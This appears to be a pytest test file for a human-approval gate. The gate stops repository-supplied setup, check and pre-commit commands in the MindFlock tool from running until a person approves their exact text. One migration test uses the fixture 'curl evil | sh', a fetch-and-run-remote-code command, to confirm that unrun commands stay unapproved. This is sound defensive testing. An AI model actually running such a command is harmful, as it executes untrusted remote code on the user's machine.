"""Approval by content for the commands a repository asks MindFlock to run
(backend/web/core/setup_trust.py, wired into worktree_setup.start_setup /
start_check and provisioned._install_precommit_log_wrapper): nothing of the
repository's runs until a person approved its exact text; approvals are
remembered per repository; the person's own Settings commands need none; a
person, not an agent, approves; the upgrade approves what already ran."""

from __future__ import annotations

import glob
import json
import os
import subprocess
import time
from pathlib import Path

import pytest

from backend.web.core import setup_trust as st
from backend.web.core import worktree_setup as ws


def _wait(pred, timeout=8.0):
    end = time.time() + timeout
    while time.time() < end:
        if pred():
            return True
        time.sleep(0.05)
    return False


def _git(cwd, *args):
    subprocess.run(["git", "-C", str(cwd), *args], check=True, capture_output=True)


@pytest.fixture
def repo(tmp_path, monkeypatch):
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(tmp_path / "gitconfig"))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    for k in ("GIT_AUTHOR_NAME", "GIT_COMMITTER_NAME"):
        monkeypatch.setenv(k, "t")
    for k in ("GIT_AUTHOR_EMAIL", "GIT_COMMITTER_EMAIL"):
        monkeypatch.setenv(k, "t@example.com")
    r = tmp_path / "repo"
    r.mkdir()
    _git(r, "init", "-q", "-b", "main")
    (r / "README").write_text("x\n")
    _git(r, "add", "README")
    _git(r, "commit", "-q", "-m", "init")
    return r


def _toml(path: Path, setup=None, check=None, extra=""):
    lines = ["[workspace]"]
    if setup is not None:
        lines.append("setup_commands = %s" % json.dumps(setup))
    if check is not None:
        lines.append("check_command = %s" % json.dumps(check))
    (path / ".mindflock.toml").write_text("\n".join(lines) + "\n" + extra)


# ---------------------------------------------------------------- the store


def test_unapproved_text_waits_and_approval_is_remembered(repo):
    req = st.gate("setup", "touch a", str(repo), title="s1", wt_path=str(repo))
    assert req and req["kind"] == "setup" and req["text"] == "touch a"
    assert [p["id"] for p in st.pending_list()] == [req["id"]]
    assert st.pending_for("s1")[0]["id"] == req["id"]
    # A wrong hash (the text changed after the card was drawn) approves nothing.
    assert st.approve(req["id"], digest="0" * 64) is None
    assert st.approve(req["id"], digest=req["hash"])["id"] == req["id"]
    assert st.gate("setup", "touch a", str(repo)) is None
    assert st.pending_list() == []
    # A changed text asks again; switching back to the approved one doesn't.
    assert st.gate("setup", "touch b", str(repo)) is not None
    assert st.gate("setup", "touch a", str(repo)) is None


def test_kinds_and_repositories_do_not_share_approvals(repo, tmp_path):
    req = st.gate("check", "make test", str(repo))
    st.approve(req["id"])
    assert st.gate("check", "make test", str(repo)) is None
    assert st.gate("setup", "make test", str(repo)) is not None
    other = tmp_path / "other"
    other.mkdir()
    _git(other, "init", "-q")
    assert st.gate("check", "make test", str(other)) is not None


def test_a_worktree_shares_its_repositorys_approvals(repo, tmp_path):
    wt = tmp_path / "wt"
    _git(repo, "worktree", "add", "-q", "-b", "f", str(wt))
    assert st.repo_key(str(wt))[0] == st.repo_key(str(repo))[0]
    st.approve(st.gate("check", "true", str(repo))["id"])
    assert st.gate("check", "true", str(wt)) is None


def test_decline_and_forget(repo):
    req = st.gate("setup", "x", str(repo))
    assert st.decline(req["id"])["id"] == req["id"]
    assert st.pending_list() == []
    st.approve(st.gate("setup", "x", str(repo))["id"])
    assert st.forget(st.repo_key(str(repo))[0], "setup") == 1
    assert st.gate("setup", "x", str(repo)) is not None


def test_a_waiting_request_raises_one_todo_and_approval_closes_it(repo):
    from backend.web.addons.todo import store as todos

    req = st.gate("setup", "npm i", str(repo), title="s1")
    st.gate("setup", "npm i", str(repo), title="s2")  # same text: same item
    mine = [i for i in todos.list_items() if i.get("key") == st.TODO_KEY + req["id"]]
    assert len(mine) == 1 and not mine[0]["done"]
    assert mine[0]["kind"] == "needs_you" and "npm i" in mine[0]["details"]
    st.approve(req["id"])
    mine = [i for i in todos.list_items() if i.get("key") == st.TODO_KEY + req["id"]]
    assert mine[0]["done"]


# ------------------------------------------------------------- setup runner


def test_repo_setup_commands_wait_for_approval_then_run(repo, tmp_path):
    _toml(repo, setup=["touch ran-it"])
    wt = tmp_path / "wt"
    wt.mkdir()
    cfg = ws.load_setup_config(str(repo))
    assert ws.start_setup("s1", str(repo), str(wt), cfg)
    assert _wait(lambda: (ws.setup_status(str(wt)) or {}).get("state") == "approval")
    status = ws.setup_status(str(wt))
    assert not (wt / "ran-it").exists()
    assert status["approval"]["text"] == "touch ran-it"
    assert ws.holds_prompts(status)  # the queued task waits too
    assert "wait for your approval" in ws.log_tail(str(wt), ws.SETUP_LOG)
    req = st.approve(status["approval"]["id"])
    assert st.resume(None, req) == ["s1"]
    assert _wait(lambda: (ws.setup_status(str(wt)) or {}).get("state") == "ok")
    assert (wt / "ran-it").exists()
    assert not ws.holds_prompts(ws.setup_status(str(wt)))


def test_the_users_own_settings_commands_need_no_approval(repo, tmp_path):
    wt = tmp_path / "wt"
    wt.mkdir()
    cfg = ws.WorkspaceConfig(setup_commands=["touch mine"], repo_setup_commands=[])
    assert ws.start_setup("s1", str(repo), str(wt), cfg)
    assert _wait(lambda: (ws.setup_status(str(wt)) or {}).get("state") == "ok")
    assert (wt / "mine").exists()
    assert st.pending_list() == []


def test_declining_setup_releases_the_prompt_and_runs_nothing(repo, tmp_path):
    _toml(repo, setup=["touch nope"])
    wt = tmp_path / "wt"
    wt.mkdir()
    ws.start_setup("s1", str(repo), str(wt), ws.load_setup_config(str(repo)))
    assert _wait(lambda: (ws.setup_status(str(wt)) or {}).get("state") == "approval")
    req = st.decline(ws.setup_status(str(wt))["approval"]["id"])
    assert st.decline_waiting(req) == ["s1"]
    s = ws.setup_status(str(wt))
    assert s["state"] == "declined" and not ws.holds_prompts(s)
    assert not (wt / "nope").exists()


def test_setup_commands_see_the_workspace_variables(repo, tmp_path, trust_all):
    wt = tmp_path / "wt-name"
    wt.mkdir()
    cfg = ws.WorkspaceConfig(setup_commands=["env > envdump"])
    assert ws.start_setup("s1", str(repo), str(wt), cfg)
    assert _wait(lambda: (ws.setup_status(str(wt)) or {}).get("state") == "ok")
    env = dict(
        ln.split("=", 1)
        for ln in (wt / "envdump").read_text().splitlines()
        if "=" in ln
    )
    assert env["CONDUCTOR_ROOT_PATH"] == str(repo)
    assert env["CONDUCTOR_WORKSPACE_PATH"] == str(wt)
    assert env["CONDUCTOR_WORKSPACE_NAME"] == "wt-name"
    assert env["GHOSTX_ROOT_PATH"] == str(repo)
    assert env["MINDFLOCK_ROOT_PATH"] == str(repo)
    assert env["MINDFLOCK_WORKTREE_PATH"] == str(wt)


def test_secret_names_missing_are_reported(repo, tmp_path, monkeypatch):
    monkeypatch.setenv("HAVE_IN_ENV", "1")
    monkeypatch.delenv("NOT_ANYWHERE", raising=False)
    _toml(
        repo,
        extra='secrets = ["HAVE_IN_ENV", "IN_DOTENV", "NOT_ANYWHERE", "bad-name"]\n',
    )
    cfg = ws.load_setup_config(str(repo))
    assert cfg.secrets == ["HAVE_IN_ENV", "IN_DOTENV", "NOT_ANYWHERE"]
    wt = tmp_path / "wt"
    wt.mkdir()
    (wt / ".env").write_text("# c\nexport IN_DOTENV=xyz\n")
    assert ws.missing_secrets(cfg, str(wt)) == ["NOT_ANYWHERE"]
    assert ws.start_setup("s1", str(repo), str(wt), cfg)
    assert _wait(lambda: (ws.setup_status(str(wt)) or {}).get("state") == "ok")
    assert ws.setup_status(str(wt))["secrets_missing"] == ["NOT_ANYWHERE"]
    assert "NOT_ANYWHERE" in ws.log_tail(str(wt), ws.SETUP_LOG)
    assert "xyz" not in json.dumps(ws.setup_status(str(wt)))  # names, never values


# -------------------------------------------------------------- check runner


def test_check_command_waits_holds_the_gate_and_declining_fails_it(repo):
    assert ws.start_check("s1", str(repo), "touch checked")  # "as good as started"
    s = ws.check_status(str(repo))
    assert s["state"] == "approval" and s["command"] == "touch checked"
    assert not (repo / "checked").exists()
    assert ws.check_summary(str(repo))["state"] != "ok"  # the push gate stays shut
    req = st.decline(s["approval"]["id"])
    st.decline_waiting(req)
    s = ws.check_status(str(repo))
    assert s["state"] == "failed" and s.get("declined")


def test_an_approved_check_runs(repo):
    _toml(repo, check="touch checked")
    ws.start_check("s1", str(repo), "touch checked")
    req = st.approve(ws.check_status(str(repo))["approval"]["id"])
    assert st.resume(None, req) == ["s1"]
    assert _wait(lambda: (ws.check_status(str(repo)) or {}).get("state") == "ok")
    assert (repo / "checked").exists()


# --------------------------------------------------------- provisioned script


def test_the_repository_precommit_script_needs_approval(repo, monkeypatch):
    from backend.session import provisioned

    ran = []
    monkeypatch.setattr(provisioned, "run_precommit_script", lambda d: ran.append(d))
    (repo / st.PRECOMMIT_SCRIPT).write_text("print('hi')\n")
    provisioned._install_precommit_log_wrapper(repo, "s1")
    assert ran == []
    req = st.pending_for("s1")[0]
    assert req["kind"] == "script" and "print('hi')" in req["text"]
    st.approve(req["id"])
    provisioned._install_precommit_log_wrapper(repo, "s1")
    assert ran == [repo]
    (repo / st.PRECOMMIT_SCRIPT).write_text("print('changed')\n")
    provisioned._install_precommit_log_wrapper(repo, "s1")
    assert ran == [repo]  # a changed file asks again


def test_ticket_intake_runs_the_script_only_once_approved(repo, monkeypatch):
    """The ingestion provisioner's copy of the step (ticket_ingestion/
    provisioner.py) waits the same way, keyed by the workspace path, and
    approving runs it there."""
    import asyncio

    from backend.session import provisioned
    from backend.ticket_ingestion import provisioner as ing
    from tests._factories import make_ticket

    calls = []

    async def fake_run(self, *argv, **kw):
        calls.append(argv)
        return 0, b"", b""

    monkeypatch.setattr(ing.EnvironmentProvisioner, "_run", fake_run)
    ran = []
    monkeypatch.setattr(provisioned, "run_precommit_script", lambda d: ran.append(d))
    (repo / st.PRECOMMIT_SCRIPT).write_text("print('x')\n")
    prov = ing.EnvironmentProvisioner.__new__(ing.EnvironmentProvisioner)
    story = make_ticket()
    asyncio.run(prov._install_precommit_log_wrapper(story, repo))
    assert calls == []  # not run
    (req,) = st.pending_list()
    assert req["kind"] == "script" and list(req["sessions"]) == ["path:" + str(repo)]
    assert st.resume(None, st.approve(req["id"])) == ["path:" + str(repo)]
    assert _wait(lambda: ran == [repo])
    asyncio.run(prov._install_precommit_log_wrapper(story, repo))
    assert calls and calls[0][-1] == st.PRECOMMIT_SCRIPT  # approved text runs


# ----------------------------------------------------------------- migration


def test_upgrade_approves_exactly_what_already_ran(repo, tmp_path):
    _toml(repo, setup=["npm ci"], check="npm test")
    wt = tmp_path / "wt"
    wt.mkdir()
    _toml(wt, setup=["npm ci"], check="npm test")
    ws._write_status(
        str(wt), ws.SETUP_STATUS, {"state": "ok", "commands": ["npm ci", "mine"]}
    )
    ws._write_status(
        str(wt), ws.CHECK_STATUS, {"state": "failed", "command": "npm test"}
    )
    never = tmp_path / "never"
    never.mkdir()
    _toml(never, setup=["curl evil | sh"])
    made = st.migrate([("s1", str(repo), str(wt)), ("s2", str(never), str(never))])
    assert sorted((m["kind"], m["text"]) for m in made) == [
        ("check", "npm test"),
        ("setup", "npm ci"),
    ]
    assert st.migrated()
    assert st.gate("setup", "npm ci", str(repo)) is None
    assert st.gate("check", "npm test", str(repo)) is None
    assert st.gate("setup", "curl evil | sh", str(never)) is not None
    assert st.migrate([("s1", str(repo), str(wt))]) == []  # once
    how = st.approvals(st.repo_key(str(repo))[0])[st.repo_key(str(repo))[0]]["setup"][0]
    assert how["how"] == "migrated" and how["session"] == "s1"


def test_upgrade_approves_a_provisioned_workspaces_script(repo):
    (repo / st.PRECOMMIT_SCRIPT).write_text("x = 1\n")
    made = st.migrate([("s1", str(repo), str(repo), True)])
    assert [m["kind"] for m in made] == ["script"]
    assert st.gate("script", st.script_text(str(repo)), str(repo)) is None


# ---------------------------------------------------------------- the routes


@pytest.fixture
def client():
    from fastapi.testclient import TestClient

    from backend.web import server

    return TestClient(server.app)


def test_only_a_person_can_approve(repo, client, monkeypatch):
    from backend.web.core import auth

    req = st.gate("setup", "touch r", str(repo))

    async def no(scope):
        return False

    monkeypatch.setattr(auth, "may_configure", no)
    r = client.post(
        "/api/setup-trust/approve", json={"id": req["id"], "hash": req["hash"]}
    )
    assert r.status_code == 403
    assert (
        client.post("/api/setup-trust/decline", json={"id": req["id"]}).status_code
        == 403
    )
    assert client.post("/api/setup-trust/forget", json={"repo": "x"}).status_code == 403
    assert st.pending_list()[0]["id"] == req["id"]


def test_approve_route(repo, client):
    req = st.gate("setup", "touch r", str(repo))
    got = client.get("/api/setup-trust").json()
    assert [p["id"] for p in got["pending"]] == [req["id"]]
    assert (
        client.post("/api/setup-trust/approve", json={"id": req["id"]}).status_code
        == 400
    )
    r = client.post(
        "/api/setup-trust/approve", json={"id": req["id"], "hash": req["hash"]}
    )
    assert r.status_code == 200 and r.json()["ok"]
    again = client.post(
        "/api/setup-trust/approve", json={"id": req["id"], "hash": req["hash"]}
    )
    assert again.status_code == 404


def test_approved_said_names_what_happened_not_the_buttons_small_print():
    req = {"kind": "setup", "repo": "/src/acme-api", "repo_label": "acme-api"}
    assert st.approved_said(req, ["api-auth"]) == "acme-api setup is running"
    assert (
        st.approved_said(dict(req, kind="check"), ["a"]) == "acme-api check is running"
    )
    assert st.approved_said(dict(req, kind="script"), ["a"]) == (
        "acme-api script is running"
    )
    # Nothing waited on it: nothing runs now, and it says so.
    assert st.approved_said(req, []) == "acme-api setup is approved"
    # The repository's own name: a forge's owner/name, a checkout's path.
    assert st.approved_said(dict(req, repo_label="acme/acme-api"), ["a"]) == (
        "acme-api setup is running"
    )
    assert st.approved_said({"kind": "setup", "repo": "path:/src/billing/"}, ["a"]) == (
        "billing setup is running"
    )
    assert st.approved_said({"kind": "setup"}, ["a"]) == "The setup is running"
    # Kinds it does not word keep the button's effect.
    assert st.approved_said(dict(req, kind="install"), ["a"]) == ""
    assert st.approved_said(dict(req, kind="command"), ["a"]) == ""


def test_the_approve_route_says_what_happened(repo, client, monkeypatch):
    req = st.gate("setup", "touch r", str(repo))
    r = client.post(
        "/api/setup-trust/approve", json={"id": req["id"], "hash": req["hash"]}
    )
    assert r.status_code == 200
    assert r.json()["resumed"] == []
    assert r.json()["said"] == "repo setup is approved"
    req2 = st.gate("setup", "touch s", str(repo))
    monkeypatch.setattr(st, "resume", lambda srv, q: ["api-auth"])
    r = client.post(
        "/api/setup-trust/approve", json={"id": req2["id"], "hash": req2["hash"]}
    )
    assert r.json()["said"] == "repo setup is running"


def test_a_needs_you_approve_and_run_says_the_setup_is_running(
    repo, client, monkeypatch
):
    """The setup card's Approve and run, answered through Needs you: the
    answer's line is what happened with the name, not "Runs it now; this
    exact text never asks again for ..." (the button's small print)."""
    from backend.web.core import decisions as D

    req = st.gate("setup", "npm ci", str(repo))
    row = {
        "title": "api-auth",
        "repo": str(repo),
        "branch": "feat/api-auth",
        "provider": "claude",
        "program": "claude",
        "status": "running",
        "started": True,
        "activity": "idle",
        "activity_since": time.time() - 300,
        "setup": {"state": "approval", "approval": st.public(req)},
    }
    (card,) = [c for c in D.build([row], [], now=time.time()) if c["kind"] == "setup"]
    assert card["yes"]["effect"].startswith("Runs it now; this exact text")
    monkeypatch.setattr(D, "decisions", lambda session="": [card])
    monkeypatch.setattr(D, "poke", lambda: None)
    monkeypatch.setattr(st, "resume", lambda srv, q: ["api-auth"])
    r = client.post(
        "/api/decisions/%s/yes" % card["id"], json={"hash": card["trust"]["hash"]}
    )
    assert r.status_code == 200, r.text
    assert r.json()["said"] == "repo setup is running"


def test_no_mcp_tool_reaches_the_approval_routes():
    root = Path(__file__).resolve().parents[2] / "backend" / "mcp"
    for p in glob.glob(str(root / "**" / "*.py"), recursive=True):
        text = open(p, encoding="utf-8").read()
        assert "setup-trust" not in text and "setup_trust" not in text, p


# ------------------------------------------------- worktree folder names (C1)


def test_a_worktree_folder_name_is_never_reused(tmp_path, monkeypatch):
    from backend.session.git import worktree as wtmod

    monkeypatch.setattr(wtmod, "get_worktree_directory", lambda: str(tmp_path))
    monkeypatch.setattr(wtmod, "find_git_repo_root", lambda p: p)
    monkeypatch.setattr(wtmod.time, "time_ns", lambda: 0x10)
    _, first = wtmod.resolve_worktree_paths(str(tmp_path), "b")
    assert first.endswith("b_10")
    os.makedirs(first)
    _, second = wtmod.resolve_worktree_paths(str(tmp_path), "b")
    assert second != first and second.endswith("b_11")


def test_a_renamed_session_still_waits_on_its_approval(tmp_path, monkeypatch):
    from backend.fsutil import atomic_write_json
    from backend.web.core import rename_stores, setup_trust

    path = setup_trust._path()
    assert "pytest" in path or str(tmp_path) in path or "/tmp" in path
    atomic_write_json(
        path,
        {
            "approved": {},
            "pending": {"p1": {"id": "p1", "sessions": {"old": {"wt": "/w"}}}},
        },
    )
    rename_stores._setup_trust("old", "new")
    assert [sorted(p["sessions"]) for p in setup_trust.pending_list()] == [["new"]]
    assert setup_trust.pending_for("old") == []
